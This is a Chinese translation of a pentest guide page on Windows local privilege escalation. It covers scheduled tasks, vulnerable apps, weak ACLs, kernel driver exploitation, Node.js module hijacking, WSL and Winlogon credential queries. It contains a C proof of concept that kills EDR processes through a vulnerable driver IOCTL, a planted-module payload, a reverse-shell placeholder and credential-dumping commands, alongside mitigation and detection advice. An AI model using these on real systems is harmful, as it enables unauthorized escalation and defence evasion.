对于已启用且使用 `cmd.exe /c` 运行 `.bat` 或 `.cmd` 文件的任务，请检查**操作参数**中指定的脚本，以及 `cmd.exe`。同样的检查也适用于解释器显式指定的文件参数，例如 PowerShell 的 `-File`。如果计划批处理文件中包含字面量 PowerShell `-File` 调用，也要检查所引用脚本的 ACL；变量、条件语句和 shell 命令串联需要手动追踪。调用者可写的脚本或父目录，只有在配置的任务主体与调用者不同，且任务确实会执行到该操作时，才构成跨账户执行的线索。仅追加的 ACL 可能会影响脚本，但较早出现的 `exit` 或其他控制流可能会导致追加的行无法执行。在断言存在权限提升之前，请确认有效 ACL、[任务执行上下文](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks)、工作目录、触发器和应用程序控制策略。清查期间不应修改脚本或启动任务。

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>可访问文件中的命名数据流

在 NTFS 上，可读文件可以包含一个命名的 `:$DATA` 数据流，其内容不会显示在普通目录列表中。对于少量相关且可访问的备份或配置文件，在打开任何内容之前，先查看数据流的**名称和大小**；Windows 可通过 [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams) 提供这些信息， PowerShell 则可通过 [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item) 提供这些信息。暗示存在秘密信息的数据流名称只能作为线索。请检查文件的有效读取权限、文件系统对数据流的支持情况、数据流是否包含可用凭据，以及这些凭据实际用于哪个账户的身份验证。日常枚举时，避免递归扫描数据流，也不要打印数据流内容。

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>计划任务 Windows Driver Kit 辅助程序输入项

可选的 Windows Driver Kit 包含 `StandaloneRunner.exe`，它可以从运行目录读取 `command.txt`、`reboot.rsf` 和项目 `working\rsf.rsf` 文件。由特权账户启动此辅助程序的计划任务或服务，可能会将对这些输入项的低权限写入权限转化为在该账户上下文中执行命令，即使辅助程序可执行文件本身受到保护也不例外。确认特权使用者，并确认**两个**附属文件均可创建或修改；仅发现该辅助程序还不足以得出结论。

对于计划任务，请检查其操作的[`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory)以及两个附属文件路径的 ACL。如果任务未指定工作目录，可执行文件所在目录只能作为待验证的线索，不能证明任务从何处读取输入项。还必须满足项目工作文件这一前提条件。检查实际任务主体，不要想当然地认为它以 SYSTEM 身份运行。

## <span class="translation-source-anchor" id="applications"></span>应用程序

### <span class="translation-source-anchor" id="installed-applications"></span>已安装的应用程序

检查**二进制文件的权限**（或许你可以覆盖某个文件并提升权限）以及**文件夹**的权限（[DLL 劫持](dll-hijacking/index.html)）。

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Checkmk Windows 代理修复路径

[CVE-2024-0670](https://checkmk.com/werk/16361)影响较旧版 Checkmk Windows 代理：这些版本会在 `C:\Windows\Temp` 中写入命令文件；如果替换失败，随后会执行一个预先存在且受到写保护的文件。供应商在 2.1.0p40、2.2.0p23、2.3.0b1 和 2.4.0b1 中修复了此问题。检查已安装版本的完整补丁级别，以及受影响的代理操作是否能够运行；仅有类似 `2.1` 这样的分支标签无法确认是否存在漏洞。枚举时可以检查版本、服务状态和 Temp 权限，而无需创建文件或触发代理命令。

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>ADSelfService Plus SAML 服务审查

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html)影响 ADSelfService Plus 6210 及更早版本；供应商已在 6211 版本中修复此问题。只有在启用过 SAML SSO（**当前启用或曾经启用**）时，此问题才相关。因此，已安装产品条目或服务路径只是线索，而非漏洞判定：请确认确切版本、SAML 配置历史、服务的网络可达性，以及服务运行所用的账户。通过该服务执行的代码将继承该账户的权限；只有在实例以 SYSTEM 身份运行时，代码执行才会获得 SYSTEM 权限。如果产品的 Backup 目录中存在可读取的 `OfflineBackup_*.ezip`，这只是另一个加密备份线索，并不表示凭据可用，也不能证明存在此 SAML 漏洞。在常规枚举期间，记录其路径和访问权限，但不要解包。

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Jenkins 控制器与域账户权限边界

在 Windows Jenkins 控制器上，应区分创建或配置作业的权限与启动作业的权限：[Jenkins 文档将它们列为独立权限，分别为 `Job/Create`、`Job/Configure` 和 `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/)。已配置的计划任务或远程触发器可能提供另一条构建途径，但请确认它已启用且构建确实会运行。执行操作时使用的是控制器或所选代理的身份；只有当作业能够访问凭据的适用范围时，存储的凭据才可用。此外，还要检查对 `JENKINS_HOME` 元数据的访问权限：Jenkins 会将凭据材料和加密密钥保存在 `credentials.xml`、`secrets/hudson.util.Secret` 和 `secrets/master.key` 中（[Jenkins 密钥存储](https://www.jenkins.io/doc/developer/security/secrets/)）。仅凭这些文件的存在并不能得知密码；请验证是否**具有读取所需文件的权限**，并确认存在独立的账户复用途径，同时切勿在共享输出中打印机密。如果该账户对 AD 用户对象具有 `scriptPath` 写入权限，请先确认脚本路径可写，并且确有以目标用户身份运行的登录流程或计划任务使用该路径，再将其视为跨用户执行。要进一步控制组，还需单独验证有效的 AD 权限。

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Azure Pipelines 自托管代理身份

对于 Azure DevOps Server 或 Azure Pipelines 项目，请区分**创建或编辑**管道的权限与**排队**运行管道及使用所选代理池的权限；[Microsoft 分别说明了管道权限](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops)和[代理池授权](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops)。如果权限较低的账户可以提交脚本步骤，并在 Windows 自托管代理上运行该管道，该步骤便会以[代理配置的操作系统账户](https://learn.microsoft.com/azure/devops/pipelines/agents/agents)身份执行。在声称发生跨用户或 SYSTEM 权限转换之前，请核实具体管道、分支/资源限制、已授权的代理池、可运行的作业以及代理服务身份。仅发现已安装的代理、项目角色或仓库写入权限，都只能作为线索；被动枚举期间，应审查权限和本地服务元数据，而不要启动构建。

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Microsoft Entra Connect Sync 凭据

[Microsoft 区分了](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) **ADSync 服务账户**（用于运行同步服务并访问其 SQL 数据库）， 以及**AD DS 连接器账户**；该账户的目录权限取决于所配置的同步功能。连接器凭据以加密形式存储在该数据库中，密钥材料则[由 ADSync 服务账户通过 DPAPI 保护](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account)。仅凭已安装的同步服务、名称看似具有本地管理员权限的组，或能够查看数据库，都无法证明凭据可解密或可实现域权限提升。请分别审查实际数据库读取权限、服务账户/密钥访问权限、安装和 SQL 布局、已配置的连接器身份，以及该身份实际拥有的 AD 权限。常规枚举只应显示服务和访问元数据，不应查询或打印已存储的机密。

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>打印机驱动程序支持 DLL 权限

已安装的打印机驱动程序可能会将支持 DLL 保存在 `C:\ProgramData` 下，并在权限更高的打印进程中加载它们。请检查具体驱动程序目录和 DLL 的 ACL，包括父目录和重解析点，即使打印机 WMI 枚举被拒绝也应如此。对于[Ricoh 打印机驱动程序问题 CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1)，报告的路径为 `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`；[原始披露](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/)描述了 `PrintIsolationHost.exe` 加载 DLL 的情况。可写 ACL 只是一个线索：在考虑拒绝项后，验证实际生效的写入权限；确认相关驱动已安装，并且会以特权身份加载该文件；还要确认供应商更新的驱动或安全程序是否已修复此问题。不要仅凭目录名称或驱动版本就推断存在漏洞。

### <span class="translation-source-anchor" id="write-permissions"></span>写入权限

检查能否修改某些配置文件来读取特殊文件，或者能否修改由管理员帐户执行的二进制文件（计划任务）。

查找系统中权限设置薄弱的文件夹/文件，可以这样做：

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Notepad++ 插件自动加载持久化/执行

Notepad++ 会自动加载其 `plugins` 子文件夹中的所有插件 DLL。如果存在可写的便携版/副本安装，将恶意插件放入其中，就能在每次启动时于 `notepad++.exe` 进程中自动执行代码（包括从 `DllMain` 和插件回调执行）。

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>启动时运行

**检查能否覆盖某个注册表项或二进制文件，使其由其他用户执行。**\
**阅读** **以下页面**，进一步了解可用于**提升权限的自动运行位置**：


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>驱动程序

有关驱动程序内存损坏原语和原语后的利用，请从[Windows 内核研究索引](../../binary-exploitation/windows-kernel-exploitation/README.md)开始。文件操作竞态和访问检查错误仍链接在下方。

查找可能存在的**第三方异常/易受攻击**驱动程序

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

如果驱动程序暴露了任意内核读/写原语（这在设计不佳的 IOCTL 处理程序中很常见），就可以直接从内核内存中窃取 SYSTEM 令牌来提升权限。<sup>[[13]](#references)</sup>分步操作方法见此处：

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

相关的 Windows 内核利用资料：

对于用户可写读/写寄存器的内核模式环形缓冲区案例，请参阅[USB MIDI 循环流变体](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming)。

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

对于易受攻击的调用会打开攻击者控制的 Object Manager 路径的竞态条件漏洞，可以通过刻意拖慢查找过程（使用最大长度的路径组件或深层目录链）将时间窗口从几微秒延长到几十微秒：

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>取消安全队列 UAF、分页池信息泄露和 I/O 环利用路径

某些 Windows 内核 LPE 利用链可以由两个单独来看都较弱的漏洞构成：一个**取消安全队列生命周期竞态**，在队列锁仍被持有时释放请求/CBD；以及一个**释放锁后再复制**的信息泄露漏洞，它会在 `RtlCopyToUser` 期间泄露已释放的分页池分配。<sup>[[29]](#references)</sup>

审计与利用说明：

- **持锁释放，随后取消**：查找成功路径中执行**获取锁 -> 完成请求/释放 -> 释放锁**的情况，而取消路径中执行**获取锁 -> 移除 I/O（陈旧指针） -> 释放锁 -> 完成已取消的 I/O**。如果成功路径在释放 CBDQ/CSQ 锁之前就调用 `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl`，那么阻塞在 `NtCancelIoFileEx -> IopCsqCancelRoutine` 中的线程之后恢复运行时，可能会将已释放的 `PFLT_CALLBACK_DATA` 传回驱动程序的移除回调。
- 用大小相同且由攻击者控制的分页池分配**重新占用已释放的队列对象**。`NPFS` 数据队列条目很有用，因为其载荷和大小都可控，之后还可以通过管道读取/窥探操作对其进行探测。如果已释放的对象内嵌链表链接，可将其覆盖为**用户内存中由伪造请求节点构成的循环链表**，使驱动程序反复处理攻击者定义的请求结构，而不是在原始链表头处停止。
- **将可预测写入升级**：如果伪造请求重定向了用于记账写入的嵌套上下文指针（时间戳 / QPC / 引用计数相邻字段），就可能获得**地址可控但数值不可控**的内核写入。在这种情况下，应针对喷射池对象的 **长度/大小** 字段，而不是最终代码/数据指针，然后枚举喷射对象，直到受损对象产生**越界分页池读取**。
- **可竞态利用的信息泄露模式**：任何执行 `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` 的系统调用都是很有希望的候选。如果攻击者能扩大被复制的缓冲区（例如，添加许多会增大序列化器最终分配大小的列表/资源条目），可靠性会更高，因为更长的复制过程会扩大替换窗口，且不一定导致系统崩溃。
- **富含指针的重新填充目标**：Windows **I/O 环**注册缓冲区数组是绝佳的信息泄露目标，因为其分页池大小由攻击者控制（`8 * regBufferCnt`），且每个元素都是指向 `_IOP_MC_BUFFER_ENTRY` 的内核指针。泄露其中一个数组，找回周围的 `IORING_OBJECT`，然后破坏 **`RegBuffers`** 和 **`RegBuffersCount`**，使后续 I/O 环操作使用攻击者伪造的条目，从而实现任意内核读写。如果唯一可用的写入能提供一个稳定字节（例如来自 `KUSER_SHARED_DATA+0x14`），则使用**重叠的非对齐写入**构造重复字节的用户指针，例如 `0x0101010101010101`，再用 `VirtualAlloc` 将其映射， 并将伪造的注册缓冲区数组放在那里。<sup>[[30]](#references)</sup>

有用的调试指标：

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

从受损的 I/O 环获得任意内核读写后，按照标准的原语后续流程窃取 SYSTEM 令牌：

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>注册表配置单元内存破坏原语

现代配置单元漏洞可让你布置确定性的内存布局、滥用可写的 HKLM/HKU 子项，并将元数据破坏转化为内核分页池溢出，而无需自定义驱动程序。此处了解完整利用链：

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>攻击者可控路径导致 `RtlQueryRegistryValues` 直接模式类型混淆

某些驱动程序接受来自用户态的注册表路径，只验证它是格式有效的 UTF-16 字符串，然后就调用 `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)`，并将 `RTL_QUERY_REGISTRY_DIRECT` 的结果写入诸如 `int readValue` 这样的栈标量。如果缺少 `RTL_QUERY_REGISTRY_TYPECHECK`，`EntryContext` 会根据注册表的**实际**类型解释，而不是开发者预期的类型。

这会产生两种有用的原语：<sup>[[24]](#references)[[25]](#references)</sup>

- **代理混淆/预言机**：由用户控制的绝对路径 `\Registry\...` 允许驱动程序查询攻击者选择的项，通过返回码/日志泄露项是否存在，有时还能读取调用者无法直接访问的值。
- **内核内存破坏**：标量目标（例如 `&readValue`）会根据注册表值类型，被类型混淆为 `REG_QWORD`、`UNICODE_STRING` 或定长二进制缓冲区。

实际利用说明：

- **Windows 8+ 缓解措施**：如果查询命中**不可信配置单元**，且使用了 `RTL_QUERY_REGISTRY_DIRECT` 却未使用 `RTL_QUERY_REGISTRY_TYPECHECK`，内核调用方会因 `KERNEL_SECURITY_CHECK_FAILURE (0x139)` 崩溃。若要保持可利用性，应寻找**可信系统配置单元中攻击者可写的注册表项**，而不是在 `HKCU` 下暂存值。
- **可信配置单元暂存**：使用 NtObjectManager 枚举 `\Registry\Machine` 下可写的子项，然后使用复制的**低完整性**令牌重新扫描，以查找可从沙盒环境访问的项：<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**：向 4 字节的 `int` 直接写入 8 字节会破坏相邻栈数据，并可能部分覆盖附近的回调/函数指针。
- **`REG_SZ` / `REG_EXPAND_SZ`**：直接模式要求 `EntryContext` 指向一个 `UNICODE_STRING`。如果代码先将攻击者可控的 `REG_DWORD` 载入栈标量，随后又将同一缓冲区用于字符串读取，攻击者便可控制 `Length`/`MaximumLength`，并部分影响 `Buffer` 指针，从而实现半可控的内核写入。
- **`REG_BINARY`**：对于大型二进制数据，直接模式会将 `EntryContext` 处的第一个 `LONG` 视为有符号缓冲区大小。如果先前读取 `REG_DWORD` 后，在复用的标量中留下了攻击者可控的**负值**，那么接下来的 `REG_BINARY` 查询就会将攻击者字节直接复制到相邻的栈槽中；这通常是覆盖完整回调指针最直接的途径。

值得重点排查的模式：**向同一个栈变量执行不同类型的注册表读取，且不重新初始化该变量**。搜索 `RTL_REGISTRY_ABSOLUTE`、`RTL_QUERY_REGISTRY_DIRECT`、复用的 `EntryContext` 指针，以及由首次注册表读取决定是否执行第二次读取的代码路径。

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>滥用设备对象缺少 FILE_DEVICE_SECURE_OPEN（LPE + 终止 EDR）

一些已签名的第三方驱动程序使用 IoCreateDeviceSecure 创建设备对象时设置了严格的 SDDL，却忘了在 DeviceCharacteristics 中设置 FILE_DEVICE_SECURE_OPEN。如果没有此标志，通过包含额外组件的路径打开设备时，安全 DACL 就不会得到强制执行；因此，任何非特权用户都可以使用类似以下命名空间路径获取句柄：<sup>[[14]](#references)</sup>

- \\。\\DeviceName\\a任何
- \\ .\\amsdk\\anyfile（来自真实案例）

用户一旦能够打开设备，就可以滥用驱动程序公开的特权 IOCTL 执行 LPE 和篡改操作。现实案例中观察到的功能包括：
- 返回对任意进程具有完全访问权限的句柄（通过 DuplicateTokenEx/CreateProcessAsUser 窃取令牌／启动 SYSTEM shell）。
- 不受限制地读写原始磁盘（离线篡改、引导时持久化技巧）。
- 终止任意进程，包括受保护进程／轻型受保护进程（PP/PPL），从而允许用户态通过内核终止 AV/EDR。

最简 PoC 模式（用户模式）：
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

开发者的缓解措施
- 创建受 DACL 限制的设备对象时，务必设置 FILE_DEVICE_SECURE_OPEN。
- 验证特权操作的调用方上下文。在允许终止进程或返回句柄之前，添加 PP/PPL 检查。
- 限制 IOCTL（访问掩码、METHOD_*、输入验证），并考虑采用经代理的模型，而非直接授予内核权限。

防御人员的检测思路
- 监控用户模式对可疑设备名称的打开操作（例如 \\ .\\amsdk*），以及可能表明存在滥用行为的特定 IOCTL 序列。
- 强制启用 Microsoft 的易受攻击驱动程序阻止列表（HVCI/WDAC/Smart App Control），并维护自己的允许／拒绝列表。


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>PATH DLL 劫持

如果你对 PATH 中某个文件夹**具有写入权限**，就可能劫持进程加载的 DLL，进而**提升权限**。<sup>[[2]](#references)</sup>

检查 PATH 中所有文件夹的权限：

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

有关如何利用此检查的更多信息：


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>通过 `C:\node_modules` 劫持 Node.js / Electron 模块解析

这是 **Windows 不受控搜索路径**的一种变体，会影响执行裸导入（例如 `require("foo")`）且预期模块**缺失**的 **Node.js** 和 **Electron** 应用。<sup>[[20]](#references)</sup>

Node 会沿目录树向上遍历，并检查每个父目录中的 `node_modules` 文件夹。在 Windows 上，这种遍历可能到达驱动器根目录，因此从 `C:\Users\Administrator\project\app.js` 启动的应用可能最终会尝试查找：<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

如果**低权限用户**能够创建 `C:\node_modules`，就可以植入恶意的 `foo.js`（或软件包目录），并等待**更高权限的 Node/Electron 进程**解析缺失的依赖项。载荷会在受害进程的安全上下文中执行，因此只要目标以管理员身份运行、由提升权限的计划任务/服务包装器启动，或由自动启动的特权桌面应用启动，就会构成 **LPE（本地权限提升）**。

以下情况尤其常见：

- 依赖项在 `optionalDependencies` 中声明<sup>[[22]](#references)</sup>
- 第三方库用 `try/catch` 包装 `require("foo")`，并在失败时继续执行
- 某个软件包已从生产构建中移除、打包时遗漏，或安装失败
- 易受攻击的 `require()` 位于依赖树深处，而非主应用程序代码中

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>查找易受攻击的目标

使用 **Procmon** 确认解析路径：<sup>[[23]](#references)</sup>

- 按 `Process Name` 筛选 = 目标可执行文件（`node.exe`、Electron 应用 EXE 或包装器进程）
- 按 `Path` `contains` `node_modules` 筛选
- 重点查看 `NAME NOT FOUND`，以及 `C:\node_modules` 下最终成功打开的记录

在解包后的 `.asar` 文件或应用程序源代码中，可留意以下代码审查模式：

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>漏洞利用

1. 通过 Procmon 或审查源代码，找出**缺失的软件包名称**。
2. 如果根查找目录尚不存在，则创建它：

```powershell
mkdir C:\node_modules
```

3. 放入名称完全匹配的模块：

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. 触发受害应用程序。如果应用尝试执行 `require("foo")` 且合法模块不存在，Node 可能会加载 `C:\node_modules\foo.js`。

符合此模式的缺失可选模块的实际案例包括 `bluebird` 和 `utf-8-validate`，但可复用的是这项**技术**：找出任何会由特权 Windows Node/Electron 进程解析的**缺失裸导入**。

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>检测与加固建议

- 当用户创建 `C:\node_modules` 或在其中写入新的 `.js` 文件/软件包时发出警报。
- 查找从 `C:\node_modules\*` 读取数据的高完整性进程。
- 在生产环境中打包所有运行时依赖项，并审查 `optionalDependencies` 的使用情况。
- 检查第三方代码中静默使用 `try { require("...") } catch {}` 的模式。
- 如果库支持，请禁用可选探测（例如，某些 `ws` 部署可通过 `WS_NO_UTF_8_VALIDATE=1` 避免探测旧版 `utf-8-validate`）。

## <span class="translation-source-anchor" id="network"></span>网络

### <span class="translation-source-anchor" id="shares"></span>共享

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>hosts 文件

检查 hosts 文件中是否硬编码了其他已知计算机

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>网络接口和 DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>开放端口

从外部检查是否存在**受限服务**

```bash
netstat -ano #Opened ports?
```

对于本地侦听程序，将其 PID 与进程所有者、可执行文件路径，以及启动它的服务或计划任务进行关联。只有在身份验证和命令控制允许的情况下，远程控制服务才能以其桌面用户身份提供访问权限。以更高权限账户运行的自定义 TCP 应用程序是一个独立的审查目标：侦听程序和二进制文件路径只是被动线索，而要通过身份验证后的内存破坏途径利用它，则需要分析该确切二进制文件及其可访问的输入。如果暴露的端口似乎属于系统进程，请将其与 [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) 进行比较，再确定后端服务；仅有转发规则并不能证明目标可访问或存在漏洞。

### <span class="translation-source-anchor" id="routing-table"></span>路由表

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>ARP 表

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>防火墙规则

[**查看此页面了解防火墙相关命令**](../basic-cmd-for-pentesters.md#firewall) **（列出规则、创建规则、关闭、关闭……）**

更多[网络枚举命令请见此处](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>适用于 Linux 的 Windows 子系统（wsl）

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

二进制文件 `bash.exe` 也可以在 `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe` 中找到

如果你获得了 root 用户权限，就可以监听任何端口（首次使用 `nc.exe` 监听端口时，系统会通过图形界面询问是否允许 `nc` 通过防火墙）。

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

若要轻松以 root 身份启动 bash，可以尝试 `--default-user root`

你可以在文件夹 `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\` 中浏览 `WSL` 文件系统

在 WSL 中拥有 Linux `root` 权限，本身并不会授予 Windows 管理员权限。如果当前 Windows 身份可以读取某个发行版的文件系统，请检查 shell 历史记录文件（包括 `/root/.bash_history`），查看其中是否记录了凭据；但要提升权限，仍然需要有效的高权限帐户和获准的身份验证途径。`LocalState\rootfs` 布局适用于较旧的 WSL 安装；WSL 2 通常会将发行版存储在 [`ext4.vhdx` 虚拟磁盘](https://learn.microsoft.com/en-us/windows/wsl/disk-space)中，因此应先确定实际的发行版和存储路径。自动枚举时，请避免输出历史记录内容。

## <span class="translation-source-anchor" id="windows-credentials"></span>Windows 凭据

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Winlogon 凭据

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

应将 `DefaultUserName` 和 `DefaultDomainName` 视为帐户上下文，而非凭据。非空的 `DefaultPassword` 或 `AltDefaultPassword` 值，表明注册表中存在明文密码。如果 `AutoAdminLogon=1`，但无法读取到明文密码，这只能作为一条线索：[Sysinternals Autologon 可能会将密码存储为 LSA 密钥](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon)， 而且，仅通过常规注册表读取无法确定该密钥是否存在或能否被取出。报告凭据泄露之前，请检查访问权限和实际的登录配置。

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>凭据管理器 / Windows 保管库

来自 [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Windows 保管库会存储服务器、网站和其他程序的用户凭据，供 **Windows** 用于**自动登录用户**。乍一看，这似乎意味着用户可以存储 Facebook、Twitter 或 Gmail 等网站的凭据，并让浏览器自动登录，但事实并非如此。

